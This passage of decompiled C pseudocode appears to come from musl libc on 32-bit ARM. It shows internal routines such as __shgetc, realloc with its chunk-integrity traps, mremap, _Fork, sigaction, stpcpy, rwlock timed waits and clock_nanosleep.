  int iVar3;
  uint uVar4;
  
  iVar3 = *(int *)(param_1 + 4);
  iVar2 = *(int *)(param_1 + 0x2c) - iVar3;
  *(int *)(param_1 + 0x78) = iVar2;
  *(int *)(param_1 + 0x7c) = iVar2 >> 0x1f;
  *(uint *)(param_1 + 0x70) = param_3;
  iVar2 = *(int *)(param_1 + 8);
  *(int *)(param_1 + 0x74) = param_4;
  if ((param_3 != 0 || param_4 != 0) &&
     (uVar4 = iVar2 - iVar3, iVar1 = (int)uVar4 >> 0x1f,
     (int)(param_4 - (iVar1 + (uint)(param_3 < uVar4))) < 0 !=
     (SBORROW4(param_4,iVar1) != SBORROW4(param_4 - iVar1,(uint)(param_3 < uVar4))))) {
    iVar2 = iVar3 + param_3;
  }
  *(int *)(param_1 + 0x68) = iVar2;
  return;
}

// ---- __shgetc @ 00020334 ----

int __shgetc(_IO_FILE *param_1)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  char *pcVar9;
  char *pcVar10;
  uint uVar11;
  
  pcVar9 = param_1->_IO_save_end;
  pcVar10 = param_1->_IO_read_ptr;
  uVar6 = (int)pcVar10 - (int)pcVar9;
  uVar2 = *(uint *)param_1->_unused2;
  iVar5 = *(int *)(param_1->_unused2 + 4);
  uVar7 = uVar6 + *(uint *)(param_1->_unused2 + 8);
  iVar8 = *(int *)(param_1->_unused2 + 0xc) + ((int)uVar6 >> 0x1f) +
          (uint)CARRY4(uVar6,*(uint *)(param_1->_unused2 + 8));
  if ((int)(iVar8 - (iVar5 + (uint)(uVar7 < uVar2))) < 0 !=
      (SBORROW4(iVar8,iVar5) != SBORROW4(iVar8 - iVar5,(uint)(uVar7 < uVar2))) ||
      uVar2 == 0 && iVar5 == 0) {
    iVar5 = __uflow(param_1);
    if (-1 < iVar5) {
      uVar2 = *(uint *)param_1->_unused2;
      uVar6 = uVar7 + 1;
      iVar8 = iVar8 + (uint)(0xfffffffe < uVar7);
      pcVar9 = param_1->_IO_read_ptr;
      pcVar10 = param_1->_IO_read_end;
      if (uVar2 != 0 || *(int *)(param_1->_unused2 + 4) != 0) {
        uVar7 = uVar2 - uVar6;
        uVar11 = (int)pcVar10 - (int)pcVar9;
        iVar3 = *(int *)(param_1->_unused2 + 4) - (iVar8 + (uint)(uVar2 < uVar6));
        iVar1 = (int)uVar11 >> 0x1f;
        if ((int)(iVar3 - (iVar1 + (uint)(uVar7 < uVar11))) < 0 !=
            (SBORROW4(iVar3,iVar1) != SBORROW4(iVar3 - iVar1,(uint)(uVar7 < uVar11)))) {
          pcVar10 = pcVar9 + uVar7;
        }
      }
      pcVar4 = param_1->_IO_save_end;
      param_1->__pad5 = (size_t)pcVar10;
      uVar2 = (int)pcVar4 - (int)pcVar9;
      *(uint *)(param_1->_unused2 + 8) = uVar2 + uVar6;
      *(uint *)(param_1->_unused2 + 0xc) = iVar8 + ((int)uVar2 >> 0x1f) + (uint)CARRY4(uVar2,uVar6);
      if (pcVar9 <= pcVar4) {
        pcVar9[-1] = (char)iVar5;
      }
      return iVar5;
    }
    pcVar9 = param_1->_IO_save_end;
    pcVar10 = param_1->_IO_read_ptr;
  }
  uVar2 = (int)pcVar9 - (int)pcVar10;
  param_1->_unused2[0] = -1;
  param_1->_unused2[1] = -1;
  param_1->_unused2[2] = -1;
  param_1->_unused2[3] = -1;
  param_1->_unused2[4] = -1;
  param_1->_unused2[5] = -1;
  param_1->_unused2[6] = -1;
  param_1->_unused2[7] = -1;
  *(uint *)(param_1->_unused2 + 8) = uVar2 + uVar7;
  *(uint *)(param_1->_unused2 + 0xc) = iVar8 + ((int)uVar2 >> 0x1f) + (uint)CARRY4(uVar2,uVar7);
  param_1->__pad5 = (size_t)pcVar10;
  return -1;
}

// ---- set_size @ 00020428 ----

void set_size(int param_1,int param_2,int param_3)

{
  param_3 = (param_2 - param_1) - param_3;
  if ((param_3 != 0) && (*(undefined1 *)(param_2 - param_3) = 0, 4 < param_3)) {
    *(int *)(param_2 + -4) = param_3;
    param_3 = 5;
    *(undefined1 *)(param_2 + -5) = 0;
  }
  *(byte *)(param_1 + -3) = (*(byte *)(param_1 + -3) & 0x1f) + (char)param_3 * ' ';
  return;
}

// ---- __libc_realloc @ 00020464 ----

void * __libc_realloc(void *param_1,uint param_2)

{
  code *pcVar1;
  void *pvVar2;
  int *piVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  uint __new_len;
  bool bVar11;
  bool bVar12;
  
  if (param_1 == (void *)0x0) {
    pvVar2 = (void *)__libc_malloc_impl(param_2);
    return pvVar2;
  }
  if (DAT_0002083c < param_2) {
    piVar3 = __errno_location();
    pvVar2 = (void *)0x0;
    *piVar3 = 0xc;
  }
  else {
    if (((uint)param_1 & 0xf) != 0) {
      pcVar1 = (code *)software_udf(0,0x205d0);
      (*pcVar1)();
    }
    uVar7 = (uint)*(ushort *)((int)param_1 + -2);
    uVar8 = *(byte *)((int)param_1 + -3) & 0x1f;
    if (*(char *)((int)param_1 + -4) != '\0') {
      if (uVar7 != 0) {
        pcVar1 = (code *)software_udf(0,0x204b4);
        (*pcVar1)();
      }
      uVar7 = *(uint *)((int)param_1 + -8);
      if ((int)uVar7 < 0x10000) {
        pcVar1 = (code *)software_udf(0,0x204c4);
        (*pcVar1)();
      }
    }
    iVar4 = uVar7 * -0x10 + -0x10;
    uVar10 = *(uint *)((int)param_1 + iVar4);
    if ((int)param_1 + iVar4 != *(int *)(uVar10 + 8)) {
      pcVar1 = (code *)software_udf(0,0x204e4);
      (*pcVar1)();
    }
    if ((*(byte *)(uVar10 + 0x14) & 0x1f) < uVar8) {
      pcVar1 = (code *)software_udf(0,0x204f8);
      (*pcVar1)();
    }
    if ((*(uint *)(uVar10 + 0xc) >> uVar8 & 1) != 0) {
      pcVar1 = (code *)software_udf(0,0x2050c);
      (*pcVar1)();
    }
    if ((*(uint *)(uVar10 + 0x10) >> uVar8 & 1) != 0) {
      pcVar1 = (code *)software_udf(0,0x20520);
      (*pcVar1)();
    }
    if (((int *)(uVar10 & DAT_00020840))[1] != *(int *)(DAT_00020844 + 0x2053c) ||
        *(int *)(uVar10 & DAT_00020840) != *(int *)(DAT_00020844 + 0x20538)) {
      pcVar1 = (code *)software_udf(0,0x20550);
      (*pcVar1)();
    }
    uVar5 = *(ushort *)(uVar10 + 0x14) >> 6 & 0x3f;
    if (uVar5 < 0x30) {
      if ((int)uVar7 < (int)(uVar8 * *(ushort *)(DAT_00020848 + 0x20578 + uVar5 * 2))) {
        pcVar1 = (code *)software_udf(0,0x20584);
        (*pcVar1)();
      }
      uVar5 = (uint)*(ushort *)(DAT_0002084c + 0x2059c + (*(ushort *)(uVar10 + 0x14) >> 5 & 0x7e));
      if ((int)(uVar8 * uVar5 + uVar5) <= (int)uVar7) {
LAB_000205b0:
        pcVar1 = (code *)software_udf(0,0x205b0);
        (*pcVar1)();
      }
    }
    else if ((*(ushort *)(uVar10 + 0x14) & 0xfc0) != 0xfc0) goto LAB_000205b0;
    if (((*(uint *)(uVar10 + 0x14) & DAT_00020840) != 0) &&
       (((*(uint *)(uVar10 + 0x14) & 0xfffff00f) >> 4) - 1 < uVar7)) {
      pcVar1 = (code *)software_udf(0,0x20608);
      (*pcVar1)();
    }
    if (((*(byte *)(uVar10 + 0x14) & 0x1f) == 0) && ((*(uint *)(uVar10 + 0x14) & DAT_00020840) != 0)
       ) {
      iVar4 = (*(uint *)(uVar10 + 0x14) & 0xfffff000) - 0x10;
    }
    else {
      iVar4 = (uint)*(ushort *)(DAT_00020850 + 0x20650 + (*(ushort *)(uVar10 + 0x14) >> 5 & 0x7e))
              << 4;
    }
    uVar7 = (uint)(*(byte *)((int)param_1 + -3) >> 5);
    iVar9 = iVar4 * (*(byte *)((int)param_1 + -3) & 0x1f) + *(int *)(uVar10 + 8) + 0x10;
    iVar6 = iVar9 + iVar4 + -4;
    if (4 < uVar7) {
      if (uVar7 != 5) {
        pcVar1 = (code *)software_udf(0,0x20680);
        (*pcVar1)();
      }
      uVar7 = *(uint *)(iVar6 + -4);
      if (uVar7 < 5) {
        pcVar1 = (code *)software_udf(0,0x20690);
        (*pcVar1)();
      }
      if (*(char *)(iVar6 + -5) != '\0') {
        pcVar1 = (code *)software_udf(0,0x206a0);
        (*pcVar1)();
      }
    }
    uVar8 = iVar6 - (int)param_1;
    if (uVar8 < uVar7) {
      pcVar1 = (code *)software_udf(0,0x206b0);
      (*pcVar1)();
    }
    if (*(char *)(iVar6 - uVar7) != '\0') {
      pcVar1 = (code *)software_udf(0,0x206c4);
      (*pcVar1)();
    }
    if (*(char *)(iVar9 + iVar4 + -4) != '\0') {
      pcVar1 = (code *)software_udf(0,0x206d4);
      (*pcVar1)();
    }
    if (DAT_00020854 <= uVar8) {
      uVar8 = DAT_00020854;
    }
    uVar5 = *(ushort *)(uVar10 + 0x14) >> 6 & 0x3f;
    if (uVar8 < param_2) {
      bVar12 = DAT_00020854 <= param_2;
      bVar11 = param_2 == DAT_00020854;
      if (bVar12 && !bVar11) {
        bVar12 = 0x2e < uVar5;
        bVar11 = uVar5 == 0x2f;
      }
      if (bVar12 && !bVar11) {
        if ((*(ushort *)(uVar10 + 0x14) & 0xfc0) != 0xfc0) {
          pcVar1 = (code *)software_udf(0,0x20780);
          (*pcVar1)();
        }
        uVar5 = (int)param_1 + ((param_2 + 0x1013) - iVar9);
        __new_len = uVar5 & DAT_00020840;
        uVar8 = *(uint *)(uVar10 + 0x14) & 0xfffff000;
        pvVar2 = *(void **)(uVar10 + 8);
        if (uVar8 != __new_len) {
          pvVar2 = mremap(pvVar2,uVar8,__new_len,1);
        }
        if (pvVar2 != (void *)0xffffffff) {
          *(uint *)(uVar10 + 0x14) = *(uint *)(uVar10 + 0x14) & 0xfff | uVar5 & 0xfffff000;
          *(void **)(uVar10 + 8) = pvVar2;
          param_1 = (void *)((int)param_1 + (int)pvVar2 + (0x10 - iVar9));
          *(undefined1 *)((int)pvVar2 + (__new_len - 4)) = 0;
          set_size(param_1,(int)pvVar2 + (__new_len - 4),param_2);
          return param_1;
        }
      }
    }
    else {
      uVar8 = param_2 + 3 >> 4;
      if (0x9f < param_2 + 3) {
        uVar10 = uVar8 + 1;
        uVar8 = (0x1e - LZCOUNT(uVar10)) * 4;
        if (*(ushort *)(DAT_00020858 + (0x1e - LZCOUNT(uVar10)) * 8 + 0x2071a) < uVar10) {
          uVar8 = uVar8 + 2;
        }
        if (*(ushort *)(DAT_0002085c + 0x20740 + uVar8 * 2) < uVar10) {
          uVar8 = uVar8 + 1;
        }
      }
      if ((int)uVar5 <= (int)(uVar8 + 1)) {
        set_size(param_1,iVar6,param_2);
        return param_1;
      }
    }
    pvVar2 = (void *)__libc_malloc_impl(param_2);
    if (pvVar2 != (void *)0x0) {
      uVar7 = (int)(iVar6 - uVar7) - (int)param_1;
      if (param_2 <= uVar7) {
        uVar7 = param_2;
      }
      memcpy(pvVar2,param_1,uVar7);
      __libc_free(param_1);
    }
  }
  return pvVar2;
}

// ---- mremap @ 00020860 ----

void * mremap(void *__addr,size_t __old_len,size_t __new_len,int __flags,...)

{
  int *piVar1;
  void *pvVar2;
  undefined1 *puVar3;
  
  if (__new_len < 0x7fffffff) {
    pvVar2 = __addr;
    puVar3 = (undefined1 *)__old_len;
    if ((__flags & 2U) != 0) {
      dummy();
      puVar3 = (undefined1 *)register0x00000054;
    }
    software_interrupt(0);
    pvVar2 = (void *)__syscall_ret(__addr,__old_len,__new_len,__flags,pvVar2,puVar3);
  }
  else {
    piVar1 = __errno_location();
    *piVar1 = 0xc;
    pvVar2 = (void *)0xffffffff;
  }
  return pvVar2;
}

// ---- dummy @ 000208d8 ----

void dummy(void)

{
  return;
}

// ---- _Fork @ 000208dc ----

void _Fork(void)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  undefined1 auStack_90 [128];
  
  __block_all_sigs(auStack_90);
  dummy(0xffffffff);
  iVar2 = __lock(DAT_00020998 + 0x20908);
  software_interrupt(0);
  if (iVar2 == 0) {
    iVar3 = (**(code **)(DAT_0002099c + 0x20924))();
    software_interrupt(0);
    *(undefined4 *)(iVar3 + -0x24) = 0;
    *(int *)(iVar3 + -0x6c) = iVar3 + -0x70;
    *(int *)(iVar3 + -0x60) = iVar3;
    *(undefined4 *)(iVar3 + -0x28) = 0;
    *(int *)(iVar3 + -0x68) = iVar3 + -0x70;
    *(undefined4 *)(DAT_000209a0 + 0x2094c) = 0;
    iVar3 = DAT_000209a4;
    pcVar1 = (char *)(DAT_000209a4 + 0x2095b);
    *(undefined4 *)(DAT_000209a4 + 0x2095c) = 0;
    if (*pcVar1 != '\0') {
      *(undefined1 *)(iVar3 + 0x2095b) = 0xff;
    }
  }
  __unlock(DAT_000209a8 + 0x20974);
  dummy(iVar2 == 0);
  __restore_sigs(auStack_90);
  __syscall_ret(iVar2);
  return;
}

// ---- __libc_sigaction @ 000209ac ----

void __libc_sigaction(int param_1,uint *param_2,undefined4 *param_3)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  uint *puVar3;
  uint *extraout_r2;
  undefined4 *extraout_r2_00;
  uint uVar4;
  undefined4 *puVar5;
  code *pcVar6;
  undefined8 uVar7;
  undefined1 auStack_3c [8];
  undefined4 local_34;
  undefined4 local_30;
  undefined1 auStack_28 [12];
  
  if (param_2 != (uint *)0x0) {
    if (1 < *param_2) {
      puVar3 = (uint *)(DAT_00020b5c + 0x209f0 + (param_1 - 1U >> 5) * 4);
      puVar5 = (undefined4 *)(DAT_00020b60 + 0x20a00);
      do {
        uVar4 = *puVar3;
        puVar2 = (undefined4 *)(1 << (param_1 - 1U & 0x1f) | uVar4);
        do {
          uVar7 = (*(code *)*puVar5)(uVar4,puVar2);
          puVar2 = (undefined4 *)((ulonglong)uVar7 >> 0x20);
          if ((int)uVar7 == 0) {
            uVar1 = 0;
            if ((*(char *)(DAT_00020b68 + 0x20a41) == '\0') &&
               (*(int *)(DAT_00020b6c + 0x20a54) == 0)) {
              local_30 = 3;
              uVar1 = 1;
              puVar2 = &local_34;
              software_interrupt(0);
              *(int *)(DAT_00020b6c + 0x20a54) = 1;
              local_34 = 0;
            }
            if ((param_2[0x21] & 0x10000000) == 0) {
              (**(code **)(DAT_00020b70 + 0x20a9c))(uVar1,puVar2);
              pcVar6 = (code *)*extraout_r2_00;
              *(undefined4 *)(DAT_00020b74 + 0x20ab4) = 1;
              (*pcVar6)();
            }
            goto LAB_00020ab8;
          }
          puVar3 = extraout_r2;
        } while (uVar4 == *extraout_r2);
      } while( true );
    }
LAB_00020ab8:
    memcpy(auStack_3c,param_2 + 1,8);
  }
  software_interrupt(0);
  puVar5 = param_3;
  if (param_3 != (undefined4 *)0x0) {
    puVar5 = (undefined4 *)0x1;
  }
  if (param_1 != 0) {
    puVar5 = (undefined4 *)0x0;
  }
  if (puVar5 != (undefined4 *)0x0) {
    *param_3 = local_34;
    param_3[0x21] = local_30;
    memcpy(param_3 + 1,auStack_28,8);
  }
  __syscall_ret(param_1);
  return;
}

// ---- sigaction @ 00020b7c ----

int sigaction(int __sig,sigaction *__act,sigaction *__oact)

{
  int *piVar1;
  int iVar2;
  int iStack_18;
  sigaction *psStack_14;
  
  iStack_18 = __sig;
  psStack_14 = __act;
  if (__sig - 0x20U < 3 || 0x3f < __sig - 1U) {
    piVar1 = __errno_location();
    iVar2 = -1;
    *piVar1 = 0x16;
  }
  else {
    if (__sig == 6) {
      __block_all_sigs(&iStack_18);
      __lock(DAT_00020c1c + 0x20be8);
    }
    iVar2 = __libc_sigaction(__sig,__act,__oact);
    if (__sig == 6) {
      __unlock(DAT_00020c20 + 0x20c10);
      __restore_sigs(&iStack_18);
    }
  }
  return iVar2;
}

// ---- __uflow @ 00020c24 ----

int __uflow(_IO_FILE *param_1)

{
  int iVar1;
  uint uVar2;
  undefined4 in_r1;
  _IO_FILE *p_Var3;
  byte local_9;
  
  local_9 = (byte)((uint)in_r1 >> 0x18);
  p_Var3 = param_1;
  iVar1 = __toread();
  if ((iVar1 == 0) &&
     (iVar1 = (*(code *)param_1->_IO_buf_end)(param_1,&local_9,1,param_1->_IO_buf_end,p_Var3),
     iVar1 == 1)) {
    uVar2 = (uint)local_9;
  }
  else {
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- stpcpy @ 00020c68 ----

char * stpcpy(char *__dest,char *__src)

{
  char cVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  
  if ((((uint)__src ^ (uint)__dest) & 3) == 0) {
    uVar5 = (uint)__src & 3;
    uVar2 = DAT_00020d18;
    iVar3 = DAT_00020d14;
    while (DAT_00020d14 = iVar3, DAT_00020d18 = uVar2, uVar5 != 0) {
      uVar5 = *(uint *)__src;
      *__dest = (char)uVar5;
      if ((char)uVar5 == '\0') {
        return (char *)(uint *)__dest;
      }
      uVar5 = (uint)((int)__src + 1) & 3;
      __dest = (char *)((int)__dest + 1);
      __src = (char *)((int)__src + 1);
      uVar2 = DAT_00020d18;
      iVar3 = DAT_00020d14;
    }
    uVar5 = *(uint *)__src;
    uVar4 = uVar5 + iVar3 & ~uVar5;
    while ((uVar4 & uVar2) == 0) {
      __src = (char *)((int)__src + 4);
      *(uint *)__dest = uVar5;
      uVar5 = *(uint *)__src;
      __dest = (char *)((int)__dest + 4);
      uVar4 = uVar5 + iVar3 & ~uVar5;
    }
  }
  uVar5 = *(uint *)__src;
  *__dest = (char)uVar5;
  if ((char)uVar5 != '\0') {
    do {
      __dest = (char *)((int)__dest + 1);
      __src = (char *)((int)__src + 1);
      cVar1 = *__src;
      *__dest = cVar1;
    } while (cVar1 != '\0');
    return (char *)(uint *)__dest;
  }
  return (char *)(uint *)__dest;
}

// ---- __timedwait_cp @ 00020d1c ----

int __timedwait_cp(undefined4 param_1,undefined4 param_2,undefined4 param_3,uint *param_4,
                  int param_5)

{
  int iVar1;
  uint *puVar2;
  int iVar3;
  int iVar4;
  uint *puVar5;
  uint uVar6;
  bool bVar7;
  uint local_40;
  int local_3c;
  int local_38;
  uint local_30;
  int local_2c;
  int local_28;
  int local_24;
  
  iVar3 = DAT_00020f14 + 0x20d30;
  if (param_4 == (uint *)0x0) {
    puVar5 = (uint *)0x0;
    iVar1 = 0;
    iVar4 = 0;
    uVar6 = 0;
  }
  else {
    if (DAT_00020f18 < param_4[2]) {
      return 0x16;
    }
    puVar5 = &local_40;
    iVar1 = __clock_gettime64(param_3,puVar5);
    if (iVar1 != 0) {
      return 0x16;
    }
    bVar7 = *param_4 < local_40;
    local_40 = *param_4 - local_40;
    local_3c = param_4[1] - (local_3c + (uint)bVar7);
    local_38 = param_4[2] - local_38;
    if (local_38 < 0) {
      bVar7 = local_40 == 0;
      local_40 = local_40 - 1;
      local_3c = local_3c - (uint)bVar7;
      local_38 = local_38 + DAT_00020f1c;
    }
    iVar1 = local_3c;
    iVar4 = local_38;
    uVar6 = local_40;
    if (local_3c < 0) {
      return 0x6e;
    }
  }
  if (param_5 != 0) {
    param_5 = 1;
  }
  if (iVar1 + (uint)(0x7fffffff < uVar6) == 0) {
    if (puVar5 == (uint *)0x0) goto LAB_00020f0c;
LAB_00020e68:
    puVar5 = &local_30;
    local_30 = uVar6;
    local_2c = iVar4;
  }
  else {
    if (puVar5 == (uint *)0x0) {
      puVar2 = (uint *)0x0;
    }
    else {
      local_24 = iVar4 >> 0x1f;
      puVar2 = &local_30;
      local_30 = uVar6;
      local_28 = iVar4;
      local_2c = iVar1;
    }
    iVar1 = __syscall_cp(DAT_00020f20,param_1,param_5 << 7,param_2,puVar2,0,0);
    if (iVar1 != -0x26) goto LAB_00020ec0;
    if (puVar5 != (uint *)0x0) {
      uVar6 = 0x7fffffff;
      goto LAB_00020e68;
    }
LAB_00020f0c:
    puVar5 = (uint *)0x0;
  }
  iVar1 = __syscall_cp(0xf0,param_1,param_5 << 7,param_2,puVar5,0,0);
  if (iVar1 == -0x26) {
    iVar1 = __syscall_cp(0xf0,param_1,0,param_2,puVar5,0,0);
  }
LAB_00020ec0:
  if (iVar1 == -0x6e || iVar1 == -4) {
    if (iVar1 == -4) {
      iVar1 = **(int **)(iVar3 + DAT_00020f24);
      if (iVar1 != 0) {
        iVar1 = 1;
      }
      iVar1 = iVar1 << 2;
    }
    else {
      iVar1 = -iVar1;
    }
  }
  else if (iVar1 == -0x7d) {
    iVar1 = 0x7d;
  }
  else {
    iVar1 = 0;
  }
  return iVar1;
}

// ---- __timedwait @ 00020f28 ----

undefined4
__timedwait(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
           undefined4 param_5)

{
  undefined4 uVar1;
  int local_1c [2];
  
  pthread_setcancelstate(1,local_1c);
  uVar1 = __timedwait_cp(param_1,param_2,param_3,param_4,param_5);
  pthread_setcancelstate(local_1c[0],(int *)0x0);
  return uVar1;
}

// ---- __set_thread_area @ 00020f84 ----
void __set_thread_area(void)

{
  code *pcVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  char *pcVar5;
  
  iVar2 = _DAT_ffff0ffc;
  iVar3 = DAT_000210e0;
  if ((*(uint *)(DAT_000210b0 + 0x20f94) & 0x8000) == 0) {
    *(int *)(DAT_000210dc + 0x21064) = DAT_000210e0;
    *(int *)(DAT_000210e4 + 0x21074) = iVar3 + -0x20;
    *(int *)(DAT_000210e8 + 0x21084) = iVar3 + -0x40;
    if (iVar2 < 2) {
      pcVar1 = (code *)software_udf(0,0x2108c);
      (*pcVar1)();
    }
    if (iVar2 == 2) {
      piVar4 = (int *)(DAT_000210ec + 0x210a0);
      iVar3 = DAT_000210f0 + 0x210a4;
LAB_00021044:
      *piVar4 = iVar3;
    }
  }
  else {
    *(int *)(DAT_000210b4 + 0x20fac) = DAT_000210b8 + 0x20fb0;
    *(int *)(DAT_000210bc + 0x20fc0) = DAT_000210c0 + 0x20fc4;
    for (piVar4 = *(int **)(DAT_000210c4 + 0x20fd8); *piVar4 != 0; piVar4 = piVar4 + 2) {
      if (*piVar4 == 0xf) {
        pcVar5 = (char *)piVar4[1];
        if (((*pcVar5 == 'v') && (pcVar5[1] == '6')) && (9 < (byte)pcVar5[2] - 0x30)) {
          *(int *)(DAT_000210cc + 0x21030) = DAT_000210d0 + 0x21034;
          piVar4 = (int *)(DAT_000210d4 + 0x21044);
          iVar3 = DAT_000210d8 + 0x21048;
          goto LAB_00021044;
        }
        break;
      }
    }
  }
  software_interrupt(0);
  return;
}

// ---- a_cas @ 000210f4 ----

int a_cas(int *param_1,int param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  
  puVar1 = (undefined4 *)(DAT_0002113c + 0x21110);
  do {
    uVar2 = (*(code *)*puVar1)(param_2,param_3,param_1);
    param_3 = (undefined4)((ulonglong)uVar2 >> 0x20);
    if ((int)uVar2 == 0) {
      return param_2;
    }
  } while (param_2 == *param_1);
  return *param_1;
}

// ---- __pthread_rwlock_timedwrlock_time64 @ 00021140 ----

uint __pthread_rwlock_timedwrlock_time64(pthread_rwlock_t *param_1,undefined4 param_2)

{
  uint uVar1;
  uint uVar2;
  undefined4 *puVar3;
  undefined4 *extraout_r1;
  int iVar4;
  int extraout_r3;
  uint uVar5;
  
  uVar1 = pthread_rwlock_trywrlock(param_1);
  if (uVar1 == 0x10) {
    iVar4 = 0x65;
    puVar3 = (undefined4 *)(DAT_0002123c + 0x2116c);
    while (((iVar4 != 1 && ((param_1->__data).__lock != 0)) && ((param_1->__data).__nr_readers == 0)
           )) {
      (*(code *)*puVar3)();
      puVar3 = extraout_r1;
      iVar4 = extraout_r3;
    }
    do {
      do {
        uVar1 = pthread_rwlock_trywrlock(param_1);
        if (uVar1 != 0x10) {
          return uVar1;
        }
        uVar1 = (param_1->__data).__lock;
      } while (uVar1 == 0);
      do {
        uVar5 = (param_1->__data).__nr_readers;
        uVar2 = a_cas(&(param_1->__data).__nr_readers,uVar5,uVar5 + 1);
      } while (uVar5 != uVar2);
      a_cas(param_1,uVar1,uVar1 | 0x80000000);
      uVar1 = __timedwait(param_1,uVar1 | 0x80000000,0,param_2,
                          (param_1->__data).__readers_wakeup ^ 0x80);
      do {
        uVar5 = (param_1->__data).__nr_readers;
        uVar2 = a_cas(&(param_1->__data).__nr_readers,uVar5,uVar5 - 1);
      } while (uVar5 != uVar2);
    } while ((uVar1 & 0xfffffffb) == 0);
  }
  return uVar1;
}

// ---- pthread_rwlock_trywrlock @ 00021240 ----

int pthread_rwlock_trywrlock(pthread_rwlock_t *__rwlock)

{
  int iVar1;
  int *extraout_r2;
  undefined4 *puVar2;
  
  puVar2 = (undefined4 *)(DAT_0002127c + 0x21254);
  do {
    iVar1 = (*(code *)*puVar2)(0,0x7fffffff);
    if (iVar1 == 0) {
      return 0;
    }
  } while (*extraout_r2 == 0);
  return 0x10;
}

// ---- pthread_setcancelstate @ 00021280 ----

int pthread_setcancelstate(int __state,int *__oldstate)

{
  uint *puVar1;
  undefined1 extraout_r3;
  undefined8 uVar2;
  
  if (2 < (uint)__state) {
    return 0x16;
  }
  uVar2 = (**(code **)(DAT_000212c4 + 0x212a0))();
  puVar1 = (uint *)((ulonglong)uVar2 >> 0x20);
  if (puVar1 != (uint *)0x0) {
    *puVar1 = (uint)*(byte *)((int)uVar2 + -0x50);
  }
  *(undefined1 *)((int)uVar2 + -0x50) = extraout_r3;
  return 0;
}

// ---- __nanosleep_time64 @ 000212c8 ----

void __nanosleep_time64(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = __clock_nanosleep(0,0,param_1,param_2);
  __syscall_ret(-iVar1);
  return;
}

// ---- __restore @ 000212ec ----

uint __restore(uint *param_1)

{
  uint uVar1;
  
  software_interrupt(0);
  software_interrupt(0);
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if (param_1[5] != param_1[7]) {
    (*(code *)param_1[9])(param_1,0);
  }
  uVar1 = *param_1;
  param_1[4] = 0;
  param_1[7] = 0;
  param_1[5] = 0;
  if ((uVar1 & 4) != 0) {
    *param_1 = uVar1 | 0x20;
    return 0xffffffff;
  }
  uVar1 = uVar1 & 0x10;
  if (uVar1 != 0) {
    uVar1 = 0xffffffff;
  }
  param_1[2] = param_1[0xb] + param_1[0xc];
  param_1[1] = param_1[0xb] + param_1[0xc];
  return uVar1;
}

// ---- __restore_rt @ 000212f4 ----

uint __restore_rt(uint *param_1)

{
  uint uVar1;
  
  software_interrupt(0);
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if (param_1[5] != param_1[7]) {
    (*(code *)param_1[9])(param_1,0);
  }
  uVar1 = *param_1;
  param_1[4] = 0;
  param_1[7] = 0;
  param_1[5] = 0;
  if ((uVar1 & 4) != 0) {
    *param_1 = uVar1 | 0x20;
    return 0xffffffff;
  }
  uVar1 = uVar1 & 0x10;
  if (uVar1 != 0) {
    uVar1 = 0xffffffff;
  }
  param_1[2] = param_1[0xb] + param_1[0xc];
  param_1[1] = param_1[0xb] + param_1[0xc];
  return uVar1;
}

// ---- __toread @ 000212fc ----

uint __toread(uint *param_1)

{
  uint uVar1;
  
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if (param_1[5] != param_1[7]) {
    (*(code *)param_1[9])(param_1,0);
  }
  uVar1 = *param_1;
  param_1[4] = 0;
  param_1[7] = 0;
  param_1[5] = 0;
  if ((uVar1 & 4) != 0) {
    *param_1 = uVar1 | 0x20;
    return 0xffffffff;
  }
  uVar1 = uVar1 & 0x10;
  if (uVar1 != 0) {
    uVar1 = 0xffffffff;
  }
  param_1[2] = param_1[0xb] + param_1[0xc];
  param_1[1] = param_1[0xb] + param_1[0xc];
  return uVar1;
}

// ---- __clock_nanosleep @ 00021380 ----

int __clock_nanosleep(uint *param_1,uint *param_2,uint *param_3,int *param_4)

{
  int iVar1;
  undefined4 uVar2;
  uint *puVar3;
  uint *puVar4;
  int *piVar5;
  uint unaff_r4;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  uint local_38;
  uint local_34;
  uint local_30;
  int local_2c;
  
  if (param_1 == (uint *)0x3) {
    return 0x16;
  }
  uVar6 = *param_3;
  uVar7 = param_3[1];
  uVar8 = param_3[2];
  bVar9 = uVar7 + (0x7fffffff < uVar6) == 0;
  if (bVar9) {
    unaff_r4 = uVar6;
  }
  puVar4 = &local_38;
  if (!bVar9) {
    local_2c = (int)uVar8 >> 0x1f;
    local_38 = uVar6;
    local_34 = uVar7;
    local_30 = uVar8;
    iVar1 = __syscall_cp(DAT_000214ac,param_1,param_2,puVar4,param_4,0,0);
    if (iVar1 != -0x26) goto LAB_000213f8;
    unaff_r4 = 0x7fffffff - ((int)uVar7 >> 0x1f);
  }
  uVar2 = DAT_000214b0;
  puVar3 = param_2;
  if (param_1 == (uint *)0x0 && param_2 == (uint *)0x0) {
    uVar2 = 0xa2;
    param_1 = puVar4;
    puVar3 = puVar4;
    puVar4 = (uint *)0x0;
  }
  local_38 = unaff_r4;
  local_34 = uVar8;
  iVar1 = __syscall_cp(uVar2,param_1,puVar3,puVar4,puVar4,0,0);
  piVar5 = param_4;
  if (param_4 != (int *)0x0) {
    piVar5 = (int *)0x1;
  }
  if (iVar1 != -4) {
    piVar5 = (int *)0x0;
  }
  if ((piVar5 != (int *)0x0) && (((uint)param_2 & 1) == 0)) {
    *param_4 = local_38 + (uVar6 - unaff_r4);
    param_4[1] = (uVar7 - (((int)unaff_r4 >> 0x1f) + (uint)(uVar6 < unaff_r4))) +
                 ((int)local_38 >> 0x1f) + (uint)CARRY4(local_38,uVar6 - unaff_r4);
    param_4[2] = local_34;
  }
LAB_000213f8:
  return -iVar1;
}

